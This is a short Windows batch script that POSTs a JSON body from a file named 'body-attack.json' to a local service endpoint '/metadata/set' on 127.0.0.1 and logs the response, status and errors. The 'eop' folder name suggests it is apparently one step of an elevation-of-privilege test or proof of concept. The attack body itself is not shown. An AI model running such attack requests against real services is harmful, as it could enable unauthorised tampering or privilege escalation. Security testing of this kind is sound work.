@echo off
curl.exe -sS -o "C:\eop425r4\out\response-attack.json" -w "%%{http_code}" -X POST "http://127.0.0.1:16601/metadata/set" -H "Content-Type: application/json" --data-binary "@C:\eop425r4\out\body-attack.json" > "C:\eop425r4\out\status-attack.txt" 2> "C:\eop425r4\out\err-attack.txt"
